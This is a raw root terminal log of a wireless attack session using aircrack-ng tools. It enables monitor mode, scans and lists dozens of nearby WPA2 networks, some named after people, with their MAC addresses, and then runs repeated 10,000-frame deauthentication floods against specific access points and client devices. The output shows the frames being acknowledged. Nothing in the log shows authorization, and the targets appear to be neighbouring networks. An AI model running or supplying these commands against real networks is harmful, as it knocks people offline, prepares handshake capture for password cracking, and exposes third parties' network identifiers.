─(root㉿Maxwell)-[/home/maxwell]
└─# airmon-ng start wlan0                                     

Found 2 processes that could cause trouble.
Kill them using 'airmon-ng check kill' before putting
the card in monitor mode, they will interfere by changing channels
and sometimes putting the interface back in managed mode

    PID Name
 128586 NetworkManager
 320831 wpa_supplicant

Requested device "wlan0" does not exist.
Run /usr/sbin/airmon-ng without any arguments to see available interfaces
                                                                                                          
┌──(root㉿Maxwell)-[/home/maxwell]
└─# airmon-ng start wlan0                                     

Found 2 processes that could cause trouble.
Kill them using 'airmon-ng check kill' before putting
the card in monitor mode, they will interfere by changing channels
and sometimes putting the interface back in managed mode

    PID Name
 128586 NetworkManager
 320831 wpa_supplicant

Requested device "wlan0" does not exist.
Run /usr/sbin/airmon-ng without any arguments to see available interfaces
                                                                                                          
┌──(root㉿Maxwell)-[/home/maxwell]
└─# airodump-ng wlan0mon                                      

 CH  1 ][ Elapsed: 6 s ][ 2022-10-24 14:13                                                                
                                                                                                          
 BSSID              PWR  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID                          
                                                                                                          
 C0:94:AD:89:C2:39  -88        2        0    0  11  130   WPA2 CCMP   PSK  TurkTelekom_ZTQ7ZZ_2.4GHz      
 18:48:59:0B:4C:1F  -84        3        0    0  13  130   WPA2 CCMP   PSK  TURKSAT-KABLONET-28F9-2.4G     
 06:18:D6:0B:AA:D1  -75        3        0    0   1  130   WPA2 CCMP   PSK  <length:  0>                   
 5C:63:BF:BD:2D:65  -75        2        0    0   1  130   WPA2 CCMP   PSK  TurkTelekom_T3821              
 CE:E7:D8:7A:3F:9A  -85        2        0    0   6  270   WPA2 CCMP   PSK  TurkTelekom_T0BDF              
 0E:EC:DA:C3:B2:B1  -84        3        0    0   6  130   WPA2 CCMP   PSK  beerfast personel              
 10:7B:EF:F6:AD:68   -1        0        0    0   6   -1                    <length:  0>                   
 DC:09:4C:4F:7B:74  -68        2        5    0   6  130   WPA2 CCMP   PSK  Eren                           
 FE:EC:DA:C3:B2:B1  -86        4        0    0   6  130   WPA2 CCMP   PSK  beerfast                       
 5C:63:BF:F2:C7:06  -78        2        2    0  11  130   WPA2 CCMP   PSK  FREEDOM                        
 D4:72:26:AD:81:AC  -83        3        0    0  11  195   WPA2 CCMP   PSK  Superbox_Wifi_9862             
 E4:FB:5D:80:9D:B8  -79        3        0    0  11  270   WPA2 CCMP   PSK  Aykut                          
 28:77:77:B6:EC:AC  -87        2        0    0   5  130   WPA2 CCMP   PSK  FiberHGW_ZT6P36_2.4GHz         
 BC:99:11:09:8D:11  -73        2       14    0   5  130   WPA2 CCMP   PSK  TurkTelekom_ZUEHK              
 7C:8B:CA:CF:D3:D4  -81        5        1    0   4  270   WPA2 CCMP   PSK  NARBED                         
 E8:37:7A:2E:CA:A9  -81        2        0    0   9  130   WPA2 CCMP   PSK  mmcnargile                     
 04:BF:6D:D3:F4:7C   -1        0        8    2   3   -1   WPA              <length:  0>                   
 30:CC:21:39:0D:F4  -36        6        0    0   3  360   WPA2 CCMP   PSK  SUPERONLINE_Wi-Fi_2242         
 18:48:59:19:57:E8  -87        2        0    0  13  130   WPA2 CCMP   PSK  TURKSAT-KABLONET-CA8D-2.4G     
 18:48:59:0D:47:E5  -67        5        1    0  13  130   WPA2 CCMP   PSK  TURKSAT-KABLONET-B30F-2.4G     
 04:18:D6:0B:AA:D1  -75        4        0    0   1  130   WPA2 CCMP   PSK  Bb                             
 E4:FB:5D:89:23:A8  -66        3        0    0   1  130   WPA2 CCMP   PSK  SUPERONLINE_WiFi_9424          
 A6:41:67:CF:43:0B  -83        4        0    0   1   65   WPA2 CCMP   PSK  iPhone                         
 E8:37:7A:5B:58:2B  -83        3        0    0   9  130   WPA2 CCMP   PSK  ttnetzyXeljyu7                 
 B8:D5:26:9E:C9:6D  -74        4        0    0   9  130   WPA2 CCMP   PSK  TurkTelekom_ZMJWY              
                                                                                                          
 BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Probes                        
Quitting...                                                                                               
                                                                                                          
┌──(root㉿Maxwell)-[/home/maxwell]
└─# airodump-ng --channel 3 --bssid 30:CC:21:39:0D:F4 wlan0mon

 CH  3 ][ Elapsed: 24 s ][ 2022-10-24 14:14                                                               
                                                                                                          
 BSSID              PWR RXQ  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID                      
                                                                                                          
 30:CC:21:39:0D:F4  -34  75      200        0    0   3  360   WPA2 CCMP   PSK  SUPERONLINE_Wi-Fi_2242     
                                                                                                          
 BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Probes                        
                                                                                                          
Quitting...                                                                                               
                                                                                                          
┌──(root㉿Maxwell)-[/home/maxwell]
└─# airodump-ng wlan0mon                                      





















 CH  7 ][ Elapsed: 6 mins ][ 2022-10-24 14:20                                                             
                                                                                                          
 BSSID              PWR  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID                          
                                                                                                          
 C0:94:AD:89:C2:39  -76        3        0    0  11  130   WPA2 CCMP   PSK  TurkTelekom_ZTQ7ZZ_2.4GHz      
 18:28:61:B8:98:1C  -78        2        0    0   1   65   WPA2 CCMP   PSK  Turan                          
 18:48:59:15:CD:F0   -1        0        0    0  13   -1                    <length:  0>                   
 1E:EC:DA:C3:B2:B1  -83       11        0    0   6  130   WPA2 CCMP   PSK  beerfastmisafir                
 DC:F8:B9:93:77:4B  -87       11        0    0  13  130   WPA2 CCMP   PSK  FiberHGW_ZT6K2C_2.4GHz         
 A4:F3:3B:AC:7D:B2  -80        7        0    0  13  130   WPA2 CCMP   PSK  FiberHGW_ZT6Q9X_2.4GHz         
 18:48:59:24:F8:4B  -86        4        0    0  13  130   WPA2 CCMP   PSK  TURKSAT-KABLONET-A515-2.4G     
 18:48:59:19:57:E8  -87        9        0    0  13  130   WPA2 CCMP   PSK  TURKSAT-KABLONET-CA8D-2.4G     
 B8:EC:A3:92:FB:16  -81        8        0    0   4  130   WPA2 CCMP   PSK  Zyxel_FB17                     
 5C:A6:E6:DC:1E:18   -1        0        0    0   3   -1                    <length:  0>                   
 5C:63:BF:F2:C7:06  -74       33        3    0  11  130   WPA2 CCMP   PSK  FREEDOM                        
 5C:63:BF:EE:03:18  -83        3        2    0   4  130   WPA2 CCMP   PSK  TurkTelekom_T52E0              
 F0:C8:50:85:FA:E0   -1        0        0    0   7   -1                    <length:  0>                   
 28:77:77:B6:EC:AC  -80       18        0    0   5  130   WPA2 CCMP   PSK  FiberHGW_ZT6P36_2.4GHz         
 30:74:96:37:2A:B5  -75       17        1    0  10  130   WPA2 CCMP   PSK  VOLKAN                         
 18:48:59:23:DE:20  -85        8        1    0  13  130   WPA2 CCMP   PSK  TURKSAT-KABLONET-ED5B-2.4G     
 90:FD:73:F5:11:25  -83       65        6    0  13  130   WPA2 CCMP   PSK  FiberHGW_ZTFZ2G_2.4GHz         
 EC:3E:B3:88:C0:50  -80       10        0    0   1  130   WPA2 CCMP   PSK  DogaGoren                      
 70:72:3C:8E:9A:98  -76       22        0    0  10  130   WPA2 CCMP   PSK  SUPERONLINE_WiFi_9319          
 18:48:59:12:45:87  -86        8        0    0  13  130   WPA2 CCMP   PSK  SUPERONLINE_WIFI_3086          
 18:48:59:20:46:6A  -84       12        1    0  11  130   WPA2 CCMP   PSK  TURKSAT-KABLONET-D531-2.4G     
 4C:9E:FF:C1:5D:C4  -83        9        1    0  11  130   WPA2 CCMP   PSK  altun2613                      
 5C:63:BF:A1:0A:D8  -80       16        1    0  10  130   WPA2 CCMP   PSK  İzci home                      
 E8:DE:27:93:60:0D  -78       10        0    0   8  130   WPA2 CCMP   PSK  TP-LINK_93600D                 
 18:D2:76:A8:40:50  -72       25       46    0   3  130   WPA2 CCMP   PSK  vodafoneNET-AUTZG3             
 08:26:97:16:CC:A0  -76        7       10    0   2  130   WPA2 CCMP   PSK  TurkTelekom_ZR9X4              
 5C:63:BF:D1:AD:31  -86        0        1    0   7  130   WPA2 CCMP   PSK  TurkTelekom_T77FC              
Quitting...                                                                                               
                                                                                                          
┌──(root㉿Maxwell)-[/home/maxwell]
└─# aireplay-ng --deauth 10000 -a C0:94:AD:89:C2:39  -c 10:07:B6:60:FD:DA mon0  
Interface mon0: 
ioctl(SIOCGIFINDEX) failed: No such device
                                                                                                          
┌──(root㉿Maxwell)-[/home/maxwell]
└─# aireplay-ng --deauth 10000 -a C0:94:AD:89:C2:39  -c 10:07:B6:60:FD:DA wlan0mon
14:24:33  Waiting for beacon frame (BSSID: C0:94:AD:89:C2:39) on channel 11
14:24:41  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0|16 ACKs]
14:24:41  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0|30 ACKs]
14:24:42  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0|28 ACKs]
14:24:42  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0|28 ACKs]
14:24:43  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0|24 ACKs]
14:24:43  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0|19 ACKs]
14:24:44  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0|28 ACKs]
14:24:45  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0| 7 ACKs]
14:24:45  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0|26 ACKs]
14:24:46  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0|27 ACKs]
14:24:46  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0|34 ACKs]
14:24:47  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0|25 ACKs]
14:24:47  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0|29 ACKs]
14:24:48  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0|25 ACKs]
14:24:48  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0|15 ACKs]
14:24:49  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0|22 ACKs]
14:24:50  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0|24 ACKs]
14:24:50  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0|22 ACKs]
14:24:51  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 1|22 ACKs]
14:24:51  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0|29 ACKs]
14:24:52  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0|19 ACKs]
14:24:52  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0|12 ACKs]
14:24:53  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0| 3 ACKs]
14:24:53  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0|18 ACKs]
14:24:54  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0| 1 ACKs]
14:24:54  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0| 8 ACKs]
14:24:55  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0|14 ACKs]
14:24:55  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0|13 ACKs]
14:24:56  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0|12 ACKs]
14:24:57  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0| 9 ACKs]
14:24:57  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0| 4 ACKs]
14:24:58  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 2| 1 ACKs]
14:24:58  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0|10 ACKs]
14:24:59  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0|17 ACKs]
14:24:59  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0|16 ACKs]
14:25:00  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0| 6 ACKs]
14:25:00  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0| 3 ACKs]
14:25:01  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0| 3 ACKs]
14:25:02  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0|17 ACKs]
14:25:02  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0|14 ACKs]
14:25:03  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0| 7 ACKs]
14:25:03  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0| 2 ACKs]
14:25:04  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0|18 ACKs]
14:25:04  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0|16 ACKs]
14:25:05  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0|21 ACKs]
14:25:05  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0| 5 ACKs]
14:25:06  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0|16 ACKs]
14:25:07  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0| 8 ACKs]
14:25:07  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0|14 ACKs]
14:25:08  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0| 3 ACKs]
14:25:08  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0| 5 ACKs]
14:25:09  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0|11 ACKs]
14:25:09  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0|17 ACKs]
14:25:10  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0|18 ACKs]
14:25:10  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 1| 2 ACKs]
14:25:11  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0| 2 ACKs]
14:25:12  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0| 0 ACKs]
14:25:12  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0| 1 ACKs]
14:25:13  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0| 0 ACKs]
14:25:13  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0| 0 ACKs]
14:25:14  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0| 1 ACKs]
14:25:14  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0| 1 ACKs]
14:25:15  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0| 8 ACKs]
14:25:15  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0| 1 ACKs]
14:25:16  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0|11 ACKs]
14:25:16  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0|17 ACKs]
14:25:17  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0|14 ACKs]
14:25:18  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0|10 ACKs]
14:25:18  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0| 4 ACKs]
14:25:19  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0|12 ACKs]
14:25:19  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0| 4 ACKs]
14:25:20  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0| 0 ACKs]
14:25:20  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0| 2 ACKs]
14:25:21  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0|15 ACKs]
14:25:21  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0|31 ACKs]
14:25:22  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0|28 ACKs]
14:25:22  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0|32 ACKs]
14:25:23  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0|32 ACKs]
14:25:24  Sending 64 directed DeAuth (code 7). STMAC: [10:07:B6:60:FD:DA] [ 0|33 ACKs]
^C
                                                                                                          
┌──(root㉿Maxwell)-[/home/maxwell]
└─# airodump-ng wlan0mon                                                          

 CH  7 ][ Elapsed: 6 s ][ 2022-10-24 14:25                                                                
                                                                                                          
 BSSID              PWR  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID                          
                                                                                                          
 D4:72:26:AD:81:AC  -63        0        0    0   6  195   WPA2 CCMP   PSK  Superbox_Wifi_9862             
 50:78:B3:E3:BE:1C  -81        1        1    0  13  130   WPA2 CCMP   PSK  FiberHGW_ZTDQ6C_2.4GHz         
 18:48:59:19:57:E8  -83        2        0    0  13  130   WPA2 CCMP   PSK  TURKSAT-KABLONET-CA8D-2.4G     
 18:48:59:15:55:17  -76        4        0    0   1  130   WPA2 CCMP   PSK  Turkusev's 2                   
 14:5F:94:E6:39:85  -64        3        0    0   1  130   WPA2 CCMP   PSK  binGoL_BoReK12                 
 DC:09:4C:4F:7B:74  -57        1        0    0   6  130   WPA2 CCMP   PSK  Eren                           
 BC:99:11:09:8D:11  -62        3       35    0   5  130   WPA2 CCMP   PSK  TurkTelekom_ZUEHK              
 5C:63:BF:71:1B:F6   -1        0        0    0  10   -1                    <length:  0>                   
 5C:63:BF:EE:03:18   -1        0        1    0   4   -1   WPA              <length:  0>                   
 7C:8B:CA:CF:D3:D4  -53        3        0    0   4  270   WPA2 CCMP   PSK  NARBED                         
 E8:37:7A:5B:58:2B  -70        2        0    0   9  130   WPA2 CCMP   PSK  ttnetzyXeljyu7                 
 B8:D5:26:9E:C9:6D  -69        3        0    0   9  130   WPA2 CCMP   PSK  TurkTelekom_ZMJWY              
 30:CC:21:39:0D:F4  -26        5        0    0   3  360   WPA2 CCMP   PSK  SUPERONLINE_Wi-Fi_2242         
 18:48:59:0D:47:E5  -70        1        0    0  13  130   WPA2 CCMP   PSK  TURKSAT-KABLONET-B30F-2.4G     
 5C:63:BF:BB:90:56  -66        2        0    0   7  130   WPA2 CCMP   PSK  Zafer-Emlak                    
 06:18:D6:0B:AA:D1  -64        5        0    0   1  130   WPA2 CCMP   PSK  <length:  0>                   
 5C:63:BF:BD:2D:65  -69        4        0    0   1  130   WPA2 CCMP   PSK  TurkTelekom_T3821              
 70:F8:2B:13:9E:94   -1        0        0    0   1   -1                    <length:  0>                   
 5C:63:BF:F6:26:EB   -1        0        0    0   1   -1                    <length:  0>                   
 04:18:D6:0B:AA:D1  -67        4        0    0   1  130   WPA2 CCMP   PSK  Bb                             
 5C:63:BF:F6:B5:5C  -72        0        0    0   1  130   WPA2 CCMP   PSK  TurkTelekom_TA774              
 E4:FB:5D:80:9D:B8  -69        2        0    0  11  270   WPA2 CCMP   PSK  Aykut                          
 5C:63:BF:F2:C7:06  -74        3        4    1  11  130   WPA2 CCMP   PSK  FREEDOM                        
                                                                                                          
 BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Probes                        
                                                                                                          
Quitting...                                                                                               
                                                                                                          
┌──(root㉿Maxwell)-[/home/maxwell]
└─# airodump-ng --channel 3 --bssid 30:CC:21:39:0D:F4 wlan0mon                    

 CH  3 ][ Elapsed: 3 mins ][ 2022-10-24 14:29                                                             
                                                                                                          
 BSSID              PWR RXQ  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID                      
                                                                                                          
 30:CC:21:39:0D:F4  -27 100     1710        0    0   3  360   WPA2 CCMP   PSK  SUPERONLINE_Wi-Fi_2242     
                                                                                                          
 BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Probes                        
                                                                                                          
Quitting...                                                                                               
                                                                                                          
┌──(root㉿Maxwell)-[/home/maxwell]
└─# airodump-ng --channel 3 --bssid 30:CC:21:39:0D:F4 wlan0mon





















 CH  3 ][ Elapsed: 0 s ][ 2022-10-24 14:29                                                                
                                                                                                          
 BSSID              PWR RXQ  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID                      
                                                                                                          
 30:CC:21:39:0D:F4  -29  83       37        0    0   3  360   WPA2 CCMP   PSK  SUPERONLINE_Wi-Fi_2242     
                                                                                                          
 BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Probes                        
                                                                                                          
Quitting...                                                                                               
                                                                                                          
┌──(root㉿Maxwell)-[/home/maxwell]
└─# airodump-ng wlan0mon                                      





















 CH 10 ][ Elapsed: 0 s ][ 2022-10-24 14:30                                                                
                                                                                                          
 BSSID              PWR  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID                          
                                                                                                          
 7C:8B:CA:CF:D3:D4  -49        2      136    0   4  270   WPA2 CCMP   PSK  NARBED                         
 30:CC:21:39:0D:F4  -29        2        0    0   3  360   WPA2 CCMP   PSK  SUPERONLINE_Wi-Fi_2242         
                                                                                                          
 BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Probes                        
                                                                                                          
 7C:8B:CA:CF:D3:D4  2A:94:7F:0C:3A:6B   -1   12e- 0      0      136                                       
Quitting...                                                                                               
                                                                                                          
┌──(root㉿Maxwell)-[/home/maxwell]
└─# airodump-ng --channel 3 --bssid 30:CC:21:39:0D:F4 wlan0mon



















 CH  3 ][ Elapsed: 2 mins ][ 2022-10-24 14:32 ][ fixed channel wlan0mon: 2                                
                                                                                                          
 BSSID              PWR RXQ  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID                      
                                                                                                          
 30:CC:21:39:0D:F4  -38  29      296        0    0   3  360   WPA2 CCMP   PSK  SUPERONLINE_Wi-Fi_2242     
                                                                                                          
 BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Probes                        
                                                                                                          
Quitting...                                                                                               
                                                                                                          
┌──(root㉿Maxwell)-[/home/maxwell]
└─# airodump-ng wlan0mon                                      





















 CH  3 ][ Elapsed: 0 s ][ 2022-10-24 14:32                                                                
                                                                                                          
 BSSID              PWR  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID                          
                                                                                                          
 18:48:59:15:CD:F0  -85        2        0    0  13  130   WPA2 CCMP   PSK  TURKSAT-KABLONET-1C3B-2.4G     
 5C:63:BF:BB:90:56  -81        2        0    0   7  130   WPA2 CCMP   PSK  Zafer-Emlak                    
                                                                                                          
 BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Probes                        
                                                                                                          
Quitting...                                                                                               
                                                                                                          
┌──(root㉿Maxwell)-[/home/maxwell]
└─# airodump-ng --channel 3 --bssid 30:CC:21:39:0D:F4 wlan0mon




















 CH  3 ][ Elapsed: 2 mins ][ 2022-10-24 14:35 ][ fixed channel wlan0mon: 2                                
                                                                                                          
 BSSID              PWR RXQ  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID                      
                                                                                                          
 30:CC:21:39:0D:F4  -35 100      815        0    0   3  360   WPA2 CCMP   PSK  SUPERONLINE_Wi-Fi_2242     
                                                                                                          
 BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Probes                        
                                                                                                          
Quitting...                                                                                               
                                                                                                          
┌──(root㉿Maxwell)-[/home/maxwell]
└─# aireplay-ng --deauth 10000 -a CE:52:60:F9:12:DB -c 12:D6:91:2E:18:10 wlan0mon
14:36:55  Waiting for beacon frame (BSSID: CE:52:60:F9:12:DB) on channel 3
14:37:05  No such BSSID available.
                                                                                                          
┌──(root㉿Maxwell)-[/home/maxwell]
└─# aireplay-ng --deauth 10000 -a CE:52:60:F9:12:DB -c 12:D6:91:2E:18:10 wlan0mon
14:37:19  Waiting for beacon frame (BSSID: CE:52:60:F9:12:DB) on channel 3
14:37:22  wlan0mon is on channel 3, but the AP uses channel 2
                                                                                                          
┌──(root㉿Maxwell)-[/home/maxwell]
└─# aireplay-ng --deauth 10000 -a CE:52:60:F9:12:DB -c 12:D6:91:2E:18:10 wlan0mon
14:38:06  Waiting for beacon frame (BSSID: CE:52:60:F9:12:DB) on channel 2
14:38:07  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [29|59 ACKs]
14:38:08  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [55|59 ACKs]
14:38:08  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [53|57 ACKs]
14:38:09  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [61|60 ACKs]
14:38:09  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [62|60 ACKs]
14:38:10  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [59|60 ACKs]
14:38:11  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [33|65 ACKs]
14:38:11  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [60|60 ACKs]
14:38:12  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|62 ACKs]
14:38:12  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|59 ACKs]
14:38:13  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|56 ACKs]
14:38:13  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|60 ACKs]
14:38:14  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|61 ACKs]
14:38:14  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [46|59 ACKs]
14:38:15  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|58 ACKs]
14:38:16  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|61 ACKs]
14:38:16  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|62 ACKs]
14:38:17  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|63 ACKs]
14:38:17  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|62 ACKs]
14:38:18  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|61 ACKs]
14:38:18  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|61 ACKs]
14:38:19  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|55 ACKs]
14:38:19  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|59 ACKs]
14:38:20  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|62 ACKs]
14:38:21  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|60 ACKs]
14:38:21  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|60 ACKs]
14:38:22  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|63 ACKs]
14:38:22  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|61 ACKs]
14:38:23  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 2|55 ACKs]
14:38:23  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|61 ACKs]
14:38:24  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|60 ACKs]
14:38:24  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|60 ACKs]
14:38:25  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|58 ACKs]
14:38:25  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|61 ACKs]
14:38:26  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|59 ACKs]
14:38:27  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [ 0|61 ACKs]
14:38:27  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [24|61 ACKs]
14:38:28  Sending 64 directed DeAuth (code 7). STMAC: [12:D6:91:2E:18:10] [36|62 ACKs]
